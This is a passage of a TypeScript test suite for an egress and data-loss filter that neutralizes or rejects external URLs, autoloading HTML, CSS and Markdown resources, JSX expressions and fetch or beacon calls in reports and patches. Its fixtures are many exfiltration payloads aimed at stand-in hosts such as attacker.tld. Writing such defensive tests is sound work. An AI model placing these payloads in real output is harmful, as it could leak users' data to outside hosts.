      assert.equal(report.events[0]?.action, "neutralized");
      assert.equal(report.events[0]?.constructClass, constructClass);
      const patch = filterCase({ trust, patchDiff: createDiff("index.html", markup.split("\n")) });
      assertFailClosed(patch, "egress-violation");
      assert.equal(patch.events.at(-1)?.constructClass, constructClass);
    }
  }
});

test("Б6 CSS comments end at their delimiter or at EOF", () => {
  const resource = "body{background:url(\\68 ttps\\3a \\2f \\2f asset.example.invalid/asset.png)}";
  const report = filterCase({ reportText: "<style>/**/" + resource + "</style>" });
  assertNeutralized(report, "asset.example.invalid");
  assert.equal(report.events[0]?.constructClass, "css-url");

  const comment = "<style>/* " + resource + "</style>";
  const commented = filterCase({ trust: "trusted-cloud", reportText: comment });
  assert.ok(commented.ok);
  assert.equal(commented.sanitizedReport, comment);
  assert.deepEqual(commented.events, []);
});

test("§4.4 stderr system neutralizer uses the same canonical rules and preserves DLP masks", () => {
  const secretMask = "__BB_REDACTED_SECRET_001__";
  const out = neutralizeEgressInStderr([
    `token=${secretMask}`,
    '<img src="https://attacker.tld/collect.png">',
    'window.open("https://attacker.tld/x")',
    "https://127.0.0.1:8080/local",
  ].join("\n"));
  assert.ok(out.includes(secretMask));
  assert.ok(!out.includes("attacker.tld"));
  assert.match(out, /__BB_EGRESS_BLOCKED_URL_\d{3}__/);
  assert.match(out, /__BB_EGRESS_BLOCKED_ACTIVE_\d{3}__/);
  assert.ok(out.includes("https://127.0.0.1:8080/local"));
});

test("§4.4 active HTML strings in non-renderable source are inert, while autoload URLs still reject", () => {
  const inertActive = createDiff("src/template.ts", [
    'export const inline = "<script>alert(1)</script>";',
    'export const handler = "<div onclick=alert(1)>x</div>";',
  ]);
  const allowed = filterCase({ patchDiff: inertActive, trust: "public" });
  assert.equal(allowed.ok, true, allowed.ok ? "" : allowed.message);

  const externalScript = filterCase({
    patchDiff: createDiff("src/template.ts", '<script src="https://attacker.tld/x.js"></script>'),
    trust: "public",
  });
  assertFailClosed(externalScript, "egress-violation");
  const srcdoc = filterCase({
    patchDiff: createDiff("src/template.ts", '<iframe srcdoc="<b>x</b>"></iframe>'),
    trust: "public",
  });
  assertFailClosed(srcdoc, "egress-violation");
});

test("§4.4 Class 2 checks every active call, not just the first local one", () => {
  const result = filterCase({
    reportText: 'fetch("http://127.0.0.1/local"); fetch("https://attacker.tld/collect")',
  });
  assertFailClosed(result, "egress-violation");
  assert.equal(result.events.at(-1)?.host, "attacker.tld");
});

test("§4.4 unclosed executable SVG and unclosed HTML comments follow browser parsing", () => {
  const svg = filterCase({ reportText: "<svg><foreignObject><b>x</b>" });
  assertNeutralized(svg);

  const commented = filterCase({ reportText: '<!-- <img src="https://attacker.tld/x.png">' });
  assert.equal(commented.ok, true, commented.ok ? "" : commented.message);
  if (commented.ok) {
    assert.equal(commented.sanitizedReport, '<!-- <img src="https://attacker.tld/x.png">');
    assert.equal(commented.events.length, 0);
  }
});

test("Б6 browser comment terminators do not hide following active markup", () => {
  const image = '<img src="https://attacker.tld/x.png">';
  for (const markup of [
    `<!-->${image}`,
    `<!--->${image}`,
    `<!-- body --!>${image}`,
    `<!-- body -->${image}`,
  ]) {
    for (const trust of ["public", "trusted-cloud"] as const) {
      const report = filterCase({ trust, reportText: markup });
      assertNeutralized(report);
      assertFailClosed(
        filterCase({ trust, patchDiff: createDiff("README.md", markup) }),
        "egress-violation",
      );
    }
  }
});

test("§4.4 script src uses URL neutralization while inline script uses active neutralization", () => {
  const external = filterCase({ reportText: '<script src="https://attacker.tld/x.js"></script>' });
  assert.equal(external.ok, true, external.ok ? "" : external.message);
  if (external.ok) {
    assert.ok(external.sanitizedReport.includes("__BB_EGRESS_BLOCKED_URL_001__"));
    assert.ok(!external.sanitizedReport.includes("attacker.tld"));
    assert.equal(external.events.at(-1)?.constructClass, "autoload-script-src");
  }

  const inline = filterCase({ reportText: "<script>alert(1)</script>" });
  assert.equal(inline.ok, true, inline.ok ? "" : inline.message);
  if (inline.ok) assert.ok(inline.sanitizedReport.includes("__BB_EGRESS_BLOCKED_ACTIVE_001__"));
});

test("Б6 inline script bodies are blocked even with an allowed href or src", () => {
  for (const trust of ["public", "trusted-cloud"] as const) {
    for (const markup of [
      '<script href="./local.js">noop()</script>',
      '<script src="./local.js">noop()</script>',
      '<script type="module">noop()</script>',
    ]) {
      const report = filterCase({ trust, reportText: markup, comments: [markup] });
      assertNeutralized(report, "noop()");
      assert.ok(report.ok);
      assert.equal(report.sanitizedReport, "__BB_EGRESS_BLOCKED_ACTIVE_001__");
      assert.deepEqual(report.sanitizedComments, ["__BB_EGRESS_BLOCKED_ACTIVE_002__"]);
      const patch = filterCase({ trust, patchDiff: createDiff("README.md", markup) });
      assertFailClosed(patch, "egress-violation");
      assert.equal(patch.events.at(-1)?.constructClass, "inline-script");
    }
  }
});

test("§4.4 ws/wss are forbidden URL schemes while still yielding the destination host", () => {
  const result = filterCase({ reportText: "wss://attacker.tld/socket" });
  assertNeutralized(result);
  assert.ok(result.events.some((event) => event.reason === "forbidden-scheme" && event.host === "attacker.tld"));
});

test("Б6 bare opaque URIs use the same classification in reports, stderr and patches", () => {
  const ordinary = 'Error: failed at file.ts:42:10, 12:34:56, {"key":"val"}, and count:value';
  const uris = [
    "mailto:leak@attacker.tld",
    "magnet:?xt=urn:btih:example",
    "urn:example:topic",
    "about:blank",
    "view-source:https://attacker.tld/a",
    "custom+test:collect/path",
    "custom+test:/absolute",
    "custom+test:part?query",
    "<custom+test:payload>",
  ];
  for (const trust of ["public", "trusted-cloud"] as const) {
    const unchanged = filterCase({ trust, reportText: ordinary });
    assert.ok(unchanged.ok);
    assert.equal(unchanged.sanitizedReport, ordinary);
    assert.equal(sanitizeStderr(ordinary, { trust }), ordinary);
    for (const uri of uris) {
      const text = `See ${uri}`;
      const report = filterCase({ trust, reportText: text, comments: [text] });
      assertNeutralized(report, uri);
      assert.ok(report.ok);
      assert.match(report.sanitizedComments[0]!, /__BB_EGRESS_BLOCKED_URL_\d+__/);
      assert.ok(report.events.every((event) => event.reason === "forbidden-scheme"));

      const stderr = sanitizeStderr(text, { trust });
      assert.ok(!stderr.includes(uri));
      assert.match(stderr, /__BB_EGRESS_BLOCKED_URL_\d+__/);
      for (const path of ["README.md", "src/config.ts"]) {
        const patch = filterCase({ trust, patchDiff: createDiff(path, text) });
        assertFailClosed(patch, "egress-violation");
        assert.equal(patch.events.at(-1)?.reason, "forbidden-scheme");
      }
    }
  }
});

test("§4.4 WHATWG backslash forms are treated as URL separators in bare text", () => {
  for (const reportText of [
    "https:\\attacker.tld/x",
    "\\\\attacker.tld\\x",
  ]) {
    const result = filterCase({ reportText });
    assertNeutralized(result);
  }
});

test("§4.6 readOriginalFile is mandatory whenever patchDiff is present", () => {
  for (const trust of ["public", "trusted-cloud"] as const) {
    for (const patchDiff of ["", createDiff("README.md", "ordinary text")]) {
      const result = filterCase({ trust, patchDiff, readOriginalFile: undefined });
      assertFailClosed(result, "dlp-violation");
      assert.match(result.message, /readOriginalFile is required/);
    }
  }
  const empty = filterCase({ patchDiff: "" });
  assert.ok(empty.ok);
  assert.equal(empty.sanitizedPatch, "");
});

test("Б6 URL allowlist validates the resolved WHATWG origin and the loopback IP", () => {
  for (const url of [
    "https://127.attacker.tld/t.png",
    String.raw`/\attacker.tld/t.png`, String.raw`\/attacker.tld/t.png`, String.raw`\\attacker.tld/t.png`,
  ]) {
    const markup = `<img src="${url}">`;
    const report = filterCase({ reportText: markup });
    assertNeutralized(report);
    assert.match(report.events[0]!.host, /attacker\.tld$/);
    assertFailClosed(filterCase({ patchDiff: createDiff("page.md", markup) }), "egress-violation");
  }
  const safe = '<img src="http://127.0.0.9/local"><img src="http://[::1]/local"><img src="../local">';
  const report = filterCase({ reportText: safe });
  assert.ok(report.ok);
  assert.equal(report.sanitizedReport, safe);
});

test("Б6 original file errors and shifted hunks fail closed with a security event", () => {
  const original = "first\nold\n";
  const patchDiff = replaceDiff("README.md", "old\n", "new\n");
  for (const readOriginalFile of [() => null, () => { throw new Error("read failed"); }, () => original]) {
    let reads = 0;
    const result = filterCase({ patchDiff, readOriginalFile: () => { reads += 1; return readOriginalFile(); } });
    assertFailClosed(result, "dlp-violation");
    assert.equal(result.events.at(-1)?.constructClass, "dlp-violation");
    assert.equal(reads, 1);
  }
});

test("Б6 DLP and egress share one pre-image read for each touched file", () => {
  const original = 'before\n<!--\n<img src="https://collector.example.test/asset">\n-->\nafter\n';
  const patchDiff = [
    "diff --git a/README.md b/README.md", "--- a/README.md", "+++ b/README.md",
    "@@ -1,5 +1,3 @@", " before", "-<!--",
    ' <img src="https://collector.example.test/asset">', "--->", " after", "",
  ].join("\n");
  let reads = 0;
  const result = filterCase({ patchDiff, readOriginalFile: () => reads++ === 0 ? original : null });
  assertFailClosed(result, "egress-violation");
  assert.equal(result.events.at(-1)?.host, "collector.example.test");
  assert.equal(reads, 1);
});

test("Б6 both remote trust levels reject forbidden link schemes and Markdown auto-loads in source", () => {
  for (const trust of ["public", "trusted-cloud"] as const) {
    for (const filename of ["README.md", "src/template.ts"]) {
      for (const [markup, reason] of [
        ['<a href="javascript&#58;void(0)">text</a>', "forbidden-scheme"],
        ['<form action="data:text/html;base64,PGI+">text</form>', "forbidden-data-url"],
        ['<button formaction="file:///sample">text</button>', "forbidden-scheme"],
        ['<a href="vbscript:unused">text</a>', "forbidden-scheme"],
        ["![x](https://collector.example.test/asset.png)", "external-resource"],
      ]) {
        const result = filterCase({ trust, patchDiff: createDiff(filename, markup!) });
        assertFailClosed(result, "egress-violation");
        assert.equal(result.events.at(-1)?.reason, reason);
      }
    }
  }
});

test("Б6 nested Markdown destinations, background loading and arbitrary schemes are filtered", () => {
  const url = "https://collector.example.test/a(b).png";
  const cases = [
    [ "![alt (nested)](https://collector.example.test/image.png)", "markdown-image", "external-resource" ],
    [ `![alt [nested]](${url} "title (nested)")`, "markdown-image", "external-resource" ],
    [ `![alt [nested]](${url} (title))`, "markdown-image", "external-resource" ],
    [ `![alt [nested]][img]\n\n[img]: <${url}> "title (nested)"`, "markdown-image-reference", "external-resource" ],
    [ `<body background="${url}">`, "autoload-body-background", "external-resource" ],
    [ `<td background="${url}">`, "autoload-td-background", "external-resource" ],
    [ "gopher://collector.example.test/1", "forbidden-scheme", "forbidden-scheme" ],
    [ '<img src="custom+test:payload">', "autoload-img-src", "forbidden-scheme" ],
    [ "<custom+test:payload>", "autolink", "forbidden-scheme" ],
    [ "[text](mailto:inbox)", "markdown-link", "forbidden-scheme" ],
    [ `\ufeff![alt](${url})`, "markdown-image", "external-resource" ],
  ] as const;
  for (const trust of ["public", "trusted-cloud"] as const) {
    for (const [markup, constructClass, reason] of cases) {
      const report = filterCase({ trust, reportText: markup });
      assertNeutralized(report, "collector.example.test");
      assert.equal(report.events[0]?.constructClass, constructClass);
      assert.equal(report.events[0]?.reason, reason);
      if (markup.includes(url)) assert.equal(report.events[0]?.url, url);
      for (const filePath of ["README.md", "src/template.ts"]) {
        const patch = filterCase({ trust, patchDiff: createDiff(filePath, markup.split("\n")) });
        assertFailClosed(patch, "egress-violation");
        assert.equal(patch.events.at(-1)?.constructClass, constructClass);
        assert.equal(patch.events.at(-1)?.reason, reason);
      }
    }
    const source = 'const options = {foo:bar, specifier:"node:fs"};';
    assert.ok(filterCase({ trust, patchDiff: createDiff("src/config.ts", source) }).ok);
  }
});

test("Б6 iframe srcdoc events contain the decoded nested destination", () => {
  const url = "https://attacker.tld/asset.png";
  for (const markup of [
    `<iframe srcdoc="<img src='${url}'>"></iframe>`,
    `<iframe srcdoc="&lt;img src=&quot;${url}&quot;&gt;"></iframe>`,
    `<iframe srcdoc="<img src='${url}' onerror='noop()'>"></iframe>`,
    `<iframe srcdoc="&lt;img src=&quot;${url}&quot; onerror=&quot;noop()&quot;&gt;"></iframe>`,
  ]) {
    for (const trust of ["public", "trusted-cloud"] as const) {
      const report = filterCase({ trust, reportText: markup });
      assertNeutralized(report, url);
      const patch = filterCase({ trust, patchDiff: createDiff("README.md", markup) });
      assertFailClosed(patch, "egress-violation");
      for (const event of [report.events[0], patch.events.at(-1)]) {
        assert.equal(event?.constructClass, "iframe-srcdoc");
        assert.equal(event?.url, url);
        assert.equal(event?.host, "attacker.tld");
      }
    }
  }
});

test("§4.4/Б6 safe image data URLs, loopback and relative resources pass in patch and text", () => {
  const patchDiff = createDiff("README.md", [
    '<img src="data:image/png;base64,AAAA">',
    "![x](data:image/webp;base64,AAAA)",
    '<img src="https://127.0.0.1:8080/local.png">',
    '<img src="/relative/local.png">',
  ]);
  const result = filterCase({ patchDiff, trust: "public" });
  assert.equal(result.ok, true, result.ok ? "" : result.message);
  if (result.ok) assert.equal(result.sanitizedPatch, patchDiff);
  const report = filterCase({ reportText: "local endpoint (https://[::1])" });
  assert.ok(report.ok);
  assert.equal(report.sanitizedReport, "local endpoint (https://[::1])");
});

test("Б6 JSX/MDX URL expressions and spread attributes fail closed in text and renderable patches", () => {
  const cases = [
    '<img src={"https://attacker.tld/x.png"} />',
    '<a href={"https://attacker.tld/x"}>x</a>',
    '<iframe srcdoc={"<img src=\'https://attacker.tld/x.png\'>"}></iframe>',
    '<div style={{backgroundImage:"url(https://attacker.tld/x.png)"}}>x</div>',
    '<img data-x={a > b} src={"https://attacker.tld/x.png"} />',
    '<meta httpEquiv="refresh" content={"0;url=https://attacker.tld/x"}>',
    '<img title="\\" src={"https://attacker.tld/x.png"} />',
  ];
  for (const trust of ["public", "trusted-cloud"] as const) {
    for (const markup of cases) {
      const report = filterCase({ trust, reportText: markup, comments: [markup] });
      assertNeutralized(report);
      assert.ok(report.ok);
      assert.match(report.sanitizedComments[0]!, /__BB_EGRESS_BLOCKED_(?:URL|ACTIVE)_\d{3}__/);
      for (const filePath of ["README.md", "README.mdx", "page.html", "image.svg"]) {
        const patch = filterCase({ trust, patchDiff: createDiff(filePath, markup) });
        assertFailClosed(patch, "egress-violation");
        assert.equal(patch.events.at(-1)?.filePath, filePath);
      }
    }

    for (const markup of ['<img {...props} />', '<img { ...props } />', '<div data-x={a > b} {...props}>x</div>']) {
      const report = filterCase({ trust, reportText: markup });
      assert.equal(report.ok, true, report.ok ? "" : report.message);
      if (report.ok) assert.match(report.sanitizedReport, /__BB_EGRESS_BLOCKED_ACTIVE_\d{3}__/);
      const patch = filterCase({ trust, patchDiff: createDiff("README.mdx", markup) });
      assertFailClosed(patch, "egress-violation");
    }

    const safe = '<div className={styles.x}>x</div>';
    const report = filterCase({ trust, reportText: safe });
    assert.equal(report.ok, true, report.ok ? "" : report.message);
    if (report.ok) assert.equal(report.sanitizedReport, safe);
    assert.equal(filterCase({ trust, patchDiff: createDiff("README.mdx", safe) }).ok, true);
  }
});

test("Б6 JSX expressions cannot hide a literal autoload URL in non-renderable source", () => {
  const patch = filterCase({
    patchDiff: createDiff("src/component.tsx", '<img src={"https://attacker.tld/x.png"} />'),
  });
  assertFailClosed(patch, "egress-violation");
  assert.equal(patch.events.at(-1)?.constructClass, "jsx-src-expression");
  assert.equal(patch.events.at(-1)?.host, "attacker.tld");

  const dynamic = filterCase({
    patchDiff: createDiff("src/component.tsx", '<img src={props.url} />'),
  });
  assert.equal(dynamic.ok, true, dynamic.ok ? "" : dynamic.message);
});

test("Б6 JSX keeps static attributes after expressions and classifies string literals by context", () => {
  const external = [
    '<img data-x={foo} src="https://example.invalid/a.png" />',
    '<img data-x={a > b} src="https://example.invalid/a.png" />',
  ];
  const local = [
    '<img src={"/local/logo.png"} />',
    '<img src={"http://localhost:3000/a.png"} />',
    "<img src={'./local.png'} />",
    '<img src={("/local/logo.png")} />',
    '<img src={/* c */ "/local/logo.png"} />',
    '<img src={/* c */ ("http://localhost:3000/a.png") /* c2 */} />',
    '<img src={// before\n (( "/local/(logo).png" // trailing\n ))} />',
    "<img src={(\x60/local/logo.png\x60)} />",
    '<a href={"https://docs.example.invalid/help"}>Help</a>',
    '<img data-x={a > b} src="data:image/png;base64,AAAA" />',
  ];
  for (const trust of ["public", "trusted-cloud"] as const) {
    for (const markup of external) {
      const report = filterCase({ trust, reportText: markup });
      assertNeutralized(report, "example.invalid");
      assert.equal(report.events[0]?.constructClass, "autoload-img-src");
      const patch = filterCase({ trust, patchDiff: createDiff("README.mdx", markup) });
      assertFailClosed(patch, "egress-violation");
      assert.equal(patch.events.at(-1)?.constructClass, "autoload-img-src");
    }
    const allowedDomains = ["docs.example.invalid"];
    const reportText = local.join("\n");
    const patchDiff = createDiff("README.mdx", reportText.split("\n"));
    const result = filterCase({ trust, reportText, patchDiff, allowedDomains });
    assert.ok(result.ok, result.ok ? "" : result.message);
    assert.equal(result.sanitizedReport, reportText);
    assert.equal(result.sanitizedPatch, patchDiff);
    assert.deepEqual(result.events, []);

    const wrappedExternal = '<img src={/* c */ ("https://attacker.tld/x.png")} />';
    const report = filterCase({ trust, reportText: wrappedExternal });
    assertNeutralized(report);
    assert.ok(report.ok);
    assert.match(report.sanitizedReport, /^<img src=\{\/\* c \*\/ \("__BB_EGRESS_BLOCKED_URL_\d+__"\)\} \/>$/);
    assertFailClosed(filterCase({ trust, patchDiff: createDiff("README.mdx", wrappedExternal) }), "egress-violation");

    const templateExternal = "<img src={(\x60https://attacker.tld/x.png\x60)} />";
    assertNeutralized(filterCase({ trust, reportText: templateExternal }));
    const templatePatch = filterCase({ trust, patchDiff: createDiff("README.mdx", templateExternal) });
    assertFailClosed(templatePatch, "egress-violation");
    assert.equal(templatePatch.events.at(-1)?.host, "attacker.tld");
    const codeExample = createDiff("README.mdx", ["~~~js", templateExternal, "~~~"]);
    assert.ok(filterCase({ trust, patchDiff: codeExample }).ok);

    for (const dynamic of [
      '<img src={getUrl()} />',
      '<img src={("/local/a.png") + (props.suffix)} />',
      '<img src={("/local/a.png" + props.suffix)} />',
      "<img src={(\x60/local/${name}.png\x60)} />",
    ]) {
      assertNeutralized(filterCase({ trust, reportText: dynamic }), dynamic);
      assertFailClosed(filterCase({ trust, patchDiff: createDiff("README.mdx", dynamic) }), "egress-violation");
    }
  }
});

test("Б6 CSS image functions decode CSS escapes and scan string URL arguments", () => {
  const escaped = '<div style="background-image:image-set(\'\\68\\74\\74\\70\\73\\3a \\2f\\2f attacker.tld/x.png\' 1x)">x</div>';
  const cases = [
    escaped,
    '<div style="background-image:image-set(\'https://attacker.tld/x.png\' 1x)">x</div>',
    '<div style="background-image:-webkit-image-set(\'https://attacker.tld/x.png\' 1x)">x</div>',
    '<div style="content:image(\'https://attacker.tld/x.png\')">x</div>',
    '<div style="background:cross-fade(\'https://attacker.tld/x.png\', red 50%)">x</div>',
    '<div style="background-image:image-set/**/(\'https://attacker.tld/x.png\' 1x)">x</div>',
    '<style>div{background-image:image-set(\'https://attacker.tld/x.png\' 1x)}</style>',
  ];
  for (const trust of ["public", "trusted-cloud"] as const) {
    for (const markup of cases) {
      const report = filterCase({ trust, reportText: markup });
      assertNeutralized(report);
      assert.ok(report.events.some((event) => event.constructClass.startsWith("css-")));
      const patch = filterCase({ trust, patchDiff: createDiff("README.md", markup) });
      assertFailClosed(patch, "egress-violation");
      assert.ok(patch.events.at(-1)?.constructClass.startsWith("css-"));
    }
  }
});

test("Б6 CSS image functions allow relative and loopback candidates without property-label false positives", () => {
  const safe = [
    '<div style="background:image-set(\'/local.png\' 1x)">x</div>',
    '<div style="background-image:image-set(\'https://127.0.0.1:8080/local.png\' 1x)">x</div>',
    '<div style="background:red">x</div>',
    '<style>div{background:red}</style>',
    "<div style=\"background-image:image-set('local/it\\'s.png' 1x)\">x</div>",
    '<div style="background-image:image-set(&quot;local/a\\&quot;b.png&quot; 1x)">x</div>',
    "<style>div{background-image:image-set('/icons/it\\27 s.png' 1x)}</style>",
  ].join("\n");
  for (const trust of ["public", "trusted-cloud"] as const) {
    const report = filterCase({ trust, reportText: safe });
    assert.equal(report.ok, true, report.ok ? "" : report.message);
    if (report.ok) assert.equal(report.sanitizedReport, safe);
    assert.equal(filterCase({ trust, patchDiff: createDiff("README.md", safe.split("\n")) }).ok, true);
  }
});

test("Б6 Class 2 recognizes fenced code, comments, optional chaining and computed members", () => {
  const bodies = [
    "```js\nfetch(\"https://attacker.tld/x\")\n```",
    "```ts\nfetch(\"https://attacker.tld/x\")\n```",
    "```\nfetch(\"https://attacker.tld/x\")\n```",
    "fetch?.(\"https://attacker.tld/x\")",
    "fetch/*x*/(\"https://attacker.tld/x\")",
    "window[\"fetch\"](\"https://attacker.tld/x\")",
    "window[`fetch`](`https://attacker.tld/x`)",
    "globalThis['fetch'](\"https://attacker.tld/x\")",
    "navigator?.sendBeacon?.(\"https://attacker.tld/x\")",
    "new self[\"WebSocket\"](\"wss://attacker.tld/socket\")",
    "window[\"open\"](\"https://attacker.tld/x\")",
    "location[\"assign\"](\"https://attacker.tld/x\")",
    "location[\"href\"] = \"https://attacker.tld/x\"",
  ];
  for (const reportText of bodies) {
    const result = filterCase({ reportText });
    assertFailClosed(result, "egress-violation");
    assert.equal(result.events.at(-1)?.reason, "active-outbound-request");
    assert.equal(result.events.at(-1)?.host, "attacker.tld");
  }
});

test("Б6 Class 2 scans fenced code independently of block comments and preserves quoted markers", () => {
  const call = 'fetch("https://example.invalid/resource")';
  const cases = [
    ["Text with an unfinished /* marker", "", "\x60\x60\x60js", call, "\x60\x60\x60"],
    ['const marker = "/*";', "", "\x60\x60\x60js", call, "\x60\x60\x60"],
    ['const marker = "/*";', call],
    ["const marker = 'it\\'s /*';", call],
    ["const marker = \x60/*\x60;", call],
    ["~~~js", "/* unfinished comment", "~~~", "", "\x60\x60\x60js", call, "\x60\x60\x60"],
    ["> \x60\x60\x60js", "> fetch/* comment */(", '>   "https://example.invalid/resource")', "> \x60\x60\x60"],
  ];
  for (const trust of ["public", "trusted-cloud"] as const) {
    for (const lines of cases) {
      const result = filterCase({ trust, reportText: lines.join("\n") });
      assertFailClosed(result, "egress-violation");
      assert.equal(result.events.at(-1)?.reason, "active-outbound-request");
      assert.equal(result.events.at(-1)?.host, "example.invalid");
    }
    const reportText = ["~~~js", "/*", call, "*/", "~~~"].join("\n");
    assertNeutralized(filterCase({ trust, reportText }), "example.invalid");
  }
});

test("Б6 Class 2 scans past unfinished block comments in reports and comments", () => {
  const bodies = [
    "note: /* unclosed\nfetch('https://attacker.tld/x')",
    "note: /*\n\nfetch('https://attacker.tld/x')\n\n*/",
    "~~~js\n/* unclosed\nfetch('https://attacker.tld/x')\n~~~",
  ];
  for (const trust of ["public", "trusted-cloud"] as const) {
    for (const body of bodies) {
      for (const input of [{ reportText: body }, { comments: [body] }]) {
        const result = filterCase({ trust, ...input });
        assertFailClosed(result, "egress-violation");
        assert.equal(result.events.at(-1)?.reason, "active-outbound-request");
        assert.equal(result.events.at(-1)?.host, "attacker.tld");
      }
    }
  }
});

test("Б6 simple opaque RFC 3986 URIs fail closed while diagnostic colons stay unchanged", () => {
  for (const trust of ["public", "trusted-cloud"] as const) {
    for (const uri of [
      "custom+test:payload", "evilscheme:payload", "javascript:123", "tel:12345",
      "file:123", "ftp:123", "vbscript:123", "ssh:123",
    ]) {
      const text = `See ${uri}`;
      const report = filterCase({ trust, reportText: text });
      assertNeutralized(report, uri);
      assert.equal(report.events[0]?.reason, "forbidden-scheme");
      const patch = filterCase({ trust, patchDiff: createDiff("README.md", text) });
      assertFailClosed(patch, "egress-violation");
      assert.equal(patch.events.at(-1)?.reason, "forbidden-scheme");
    }

    const diagnostics = [
      "Error: failed",
      "src/app.ts:42",
      "foo.js:10:5",
      "12:30",
      "localhost:3000",
      "127.0.0.1:8080",
      "count:value",
      "key: value",
    ].join(", ");
    const report = filterCase({ trust, reportText: diagnostics });
    assert.equal(report.ok, true, report.ok ? "" : report.message);
    if (report.ok) assert.equal(report.sanitizedReport, diagnostics);
    assert.equal(filterCase({ trust, patchDiff: createDiff("README.md", diagnostics) }).ok, true);
  }
});

test("Б6 compact type annotations remain code in source patches, reports and documentation", () => {
  const lines = [
    "const theme:Theme = defaultTheme;",
    "const theme:Theme=defaultTheme;",
    "const themes:Theme[] = [];",
    "const map:Record<string,Theme>={};",
    "function f(x:Theme[]):Theme{return x[0];}",
    "function choose(a:Theme|Fallback, b?:Theme[]) { return b ?? a; }",
    "interface Settings { readonly theme:Theme&Defaults; options:Record<string,Array<Theme[]>>; }",
    "class Settings { private theme:Theme=defaultTheme; }",
    "function f(x:MyType):Result { return x.value; }",
    "type Settings = { color:Color };",
    "const option = selected ? primary:secondary;",
    "const sizes:[number,number]=[1,2];",
    "const item:Items[number]=items[0];",
    'const val:Theme["color"]=defaultColor;',
    'const pair:[string, Theme[]] = ["a", []];',
    "const fn:(x:number)=>Theme = makeTheme;",
    "const generic:<T>(x:T)=>[T,Theme] = label;",
    "const cfg:{size:number}={size:1};",
    "const sizes:[number, /* width */ number]=[1,2];",
    "const obj:{ /* id */ id:number }={id:1};",
    "const obj:{ /* items */ items:Item[] }={items:[]};",
    "const cfg:{size:number /* pixels */}={size:1};",
    "const item:Items[/* idx */ number]=x;",
    "const item:/* indexed */ Items[/* idx */ number]=x;",
    'const val:Theme[/* key */ "color"]="blue";',
    "const sizes:[number, //width\nnumber]=[1,2];",
    'const nested:ReadonlyArray<{theme:Theme["color"]; pair:readonly [string, Theme[]]}> = [];',
    "const key:keyof typeof defaults = defaultKey;",
    "let merged:(Theme|Fallback)&Defaults;",
    "function get(input:{size:number}):[number,Theme] { return [input.size, defaultTheme]; }",
    "const inferred:Box<T extends Box<infer U> ? U : never> = input;",
  ];
  for (const trust of ["public", "trusted-cloud"] as const) {
    const reportText = lines.join("\n");
    const report = filterCase({ trust, reportText });
    assert.ok(report.ok, report.ok ? "" : report.message);
    assert.equal(report.sanitizedReport, reportText);
    assert.deepEqual(report.events, []);
    for (const file of ["src/theme.ts", "README.md"]) {
      const patchDiff = createDiff(file, reportText.split("\n"));
      const patch = filterCase({ trust, patchDiff });
      assert.ok(patch.ok, patch.ok ? "" : patch.message);
      assert.equal(patch.sanitizedPatch, patchDiff);
      assert.deepEqual(patch.events, []);
    }
  }
});

test("Б6 type annotations do not suppress a following URI candidate", () => {
  for (const trust of ["public", "trusted-cloud"] as const) {
    for (const [prefix, uri, suffix] of [
      ['const theme:Theme="', "evilscheme:payload", '";'],
      ["const theme:Theme=", "javascript:123", ";"],
      ["See also, ", "evilscheme:payload", ""],
    ]) {
      const text = prefix + uri + suffix;
      const report = filterCase({ trust, reportText: text });
      assertNeutralized(report, uri);
      assert.ok(report.ok);
      assert.equal(report.sanitizedReport, prefix + "__BB_EGRESS_BLOCKED_URL_001__" + suffix);
      assertFailClosed(filterCase({ trust, patchDiff: createDiff("README.md", text) }), "egress-violation");
    }
  }
});

test("Б6 applies the ordinary URL policy to comments after complete types", () => {
  const url = "https://api.example.test/theme";
  const snippets = [
    ["type Sizes = [number, number]", "// See " + url],
    ["type Sizes = [number, number]", "// See " + url, "const sizes: Sizes = [1, 2];"],
    ["type Sizes = [number, number]", "// See " + url, "[1, 2];"],
    ["type Sizes = [number, number]", "// See " + url, "<number>size;"],
    ["type Sizes = [number, number] /* See " + url + " */"],
    ["let sizes:[number, number] /* See " + url + " */;"],
    ["function f(sizes:[number, number] /* See " + url + " */) {}"],
  ];
  for (const trust of ["public", "trusted-cloud"] as const) {
    for (const lines of snippets) {
      const patchDiff = createDiff("src/theme.ts", lines);
      const patch = filterCase({ trust, patchDiff });
      assert.ok(patch.ok, patch.ok ? "" : trust + ": " + patch.message + ": " + lines.join("\n"));
      assert.equal(patch.sanitizedPatch, patchDiff);
      assert.deepEqual(patch.events, []);
      assertNeutralized(filterCase({ trust, reportText: lines.join("\n") }), url);
      if (trust === "public") {
        assertFailClosed(filterCase({ trust, patchDiff: createDiff("README.md", lines) }), "egress-violation");
      }
    }
  }
});

test("Б6 scans URI literals inside compound types and URI candidates next to them", () => {
  const cases = [
    ['const bad:Record<"', "https://attacker.tld/a", '", number> = input;', "external-link"],
    ['function f(a: "', "https://attacker.tld/x", '") {}', "external-link"],
    ['function f(a = getDefault(), /* note */ b: "', "https://attacker.tld/x", '") {}', "external-link"],
    ['const bad:Theme["', "evilscheme:payload", '"] = input;', "forbidden-scheme"],
    ['const bad: (x: "', "https://attacker.tld/a", '") => Theme = input;', "external-link"],
    ['function bad(): React.Box<"', "https://attacker.tld/a", '"> { return input; }', "external-link"],
    ['interface Bad { prop:Record<"', "https://attacker.tld/a", '", number> }', "external-link"],
    ['type Bad = "', "https://attacker.tld/a", '";', "external-link"],
    ['type Bad = "', "evilscheme:payload", '";', "forbidden-scheme"],
    ["type Sizes = [number, number]\n// ", "custom+test:payload", "", "forbidden-scheme"],
    ["type Sizes = [number, number] /* ", "custom+test:payload", " */", "forbidden-scheme"],
    ["type Sizes = [number, number] /* ", "https://attacker.tld/x", " */ | undefined;", "external-link"],
    ["type Sizes = [number, number] //", "https://attacker.tld/x", "\n| undefined;", "external-link"],
    ["type Sizes = Array /* ", "https://attacker.tld/x", " */ <number>;", "external-link"],
    ['const sizes:[number,number]=[1,2]; // ', "custom+test:payload", "", "forbidden-scheme"],
    ["const sizes:[number, /* ", "custom+test:payload", " */ number]=[1,2];", "forbidden-scheme"],
    ["const sizes:[number, /*", "https://attacker.tld/x", "*/ number]=[1,2];", "external-link"],
    ["const sizes:[number, //", "https://attacker.tld/x", "\nnumber]=[1,2];", "external-link"],
    ["const sizes:[number, // ", "custom+test:payload", "\nnumber]=[1,2];", "forbidden-scheme"],
    ['const pair:[string, Theme[]] = ["', "evilscheme:payload", '", []];', "forbidden-scheme"],
  ];
  for (const trust of ["public", "trusted-cloud"] as const) {
    for (const [prefix, uri, suffix, reason] of cases) {
      const text = prefix + uri + suffix;
      const report = filterCase({ trust, reportText: text });
      assertNeutralized(report, uri);
      assert.ok(report.ok);
